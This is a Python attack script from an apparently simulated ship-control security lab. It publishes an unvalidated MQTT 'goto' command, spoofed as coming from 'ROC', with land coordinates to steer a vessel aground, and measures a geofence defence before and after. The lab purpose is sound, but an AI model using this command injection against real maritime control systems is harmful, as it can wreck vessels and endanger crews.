"""
⑤ 좌초 유도 (Manipulation of Control) — PART C · 지현진
------------------------------------------------------
MITRE ATT&CK for ICS : T0831 (Manipulation of Control)
STRIDE               : Tampering

[취약 원리]
  제어기가 목적지 좌표를 전혀 검증하지 않는다 (육지·운항 구역 밖 검사 없음).
  → 목적지를 육지(섬)로 지정하면 배가 그대로 섬으로 돌진한다.

[피해]
  좌초. 사이버 명령 하나가 선박 파손이라는 '물리 피해'로 직결된다.
  ROC 지도(8080)에서 배가 영흥도 쪽 육지로 향하는 게 보인다.

[대책 — 4차]
  지오펜스: 운항 구역 밖 / 육지 목적지를 배 스스로 거부(마지막 방어선).
  → 지오펜스 적용 시 아래 명령은 거부되어 이탈 0 이 되어야 한다. (전후 비교 측정)

※ 시뮬레이터 안에서만 동작. 기본 대상은 ship_b.
  실행:  docker compose run --rm attacker python attacker/c_ground_ship.py
"""
import argparse

import c_common as cc

# 영흥도(경기만) 육지 좌표 — 지도상 섬 위. 이 지점을 목적지로 주면 배가 좌초한다.
LAND_LAT, LAND_LON = 37.2450, 126.4850


def run_once(ship="ship_b", lat=LAND_LAT, lon=LAND_LON, watch=35):
    print(f"[⑤ 좌초 유도] 대상 {ship} → goto 육지 좌표 ({lat}, {lon}) · 지오펜스 없음", flush=True)
    before = cc.snapshot(ship)
    d_before = cc.haversine_m(before["lat"], before["lon"], lat, lon) if before else None

    c = cc.mqtt_connect("attacker-c-ground")
    cc.publish_command(c, ship, {"cmd": "goto", "lat": lat, "lon": lon, "source": "ROC"})
    print("    육지 목적지 명령 발행 — 제어기가 좌표 검증 없이 수용.", flush=True)

    after = cc.wait_states([ship], watch).get(ship)
    c.loop_stop()
    c.disconnect()

    d_after = cc.haversine_m(after["lat"], after["lon"], lat, lon) if after else None
    approaching = bool(d_before is not None and d_after is not None and d_after < d_before)
    print(f"[결과] 육지까지 남은 거리 {d_before:.0f} m → {d_after:.0f} m · 접근 중 = "
          f"{'YES (좌초 유도 성공)' if approaching else 'NO'}", flush=True)
    print("       지오펜스(4차) 적용 시 이 명령은 거부되어야 함 — 전후 비교 지표.", flush=True)
    return {"attack": "ground_ship", "ship": ship,
            "accepted": approaching,
            "dist_to_land_m": round(d_after, 1) if d_after is not None else None}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="⑤ 좌초 유도 (육지 목적지 주입)")
    ap.add_argument("--ship", default="ship_b")
    ap.add_argument("--lat", type=float, default=LAND_LAT)
    ap.add_argument("--lon", type=float, default=LAND_LON)
    ap.add_argument("--watch", type=int, default=35, help="관찰 시간(초)")
    a = ap.parse_args()
    run_once(a.ship, a.lat, a.lon, a.watch)
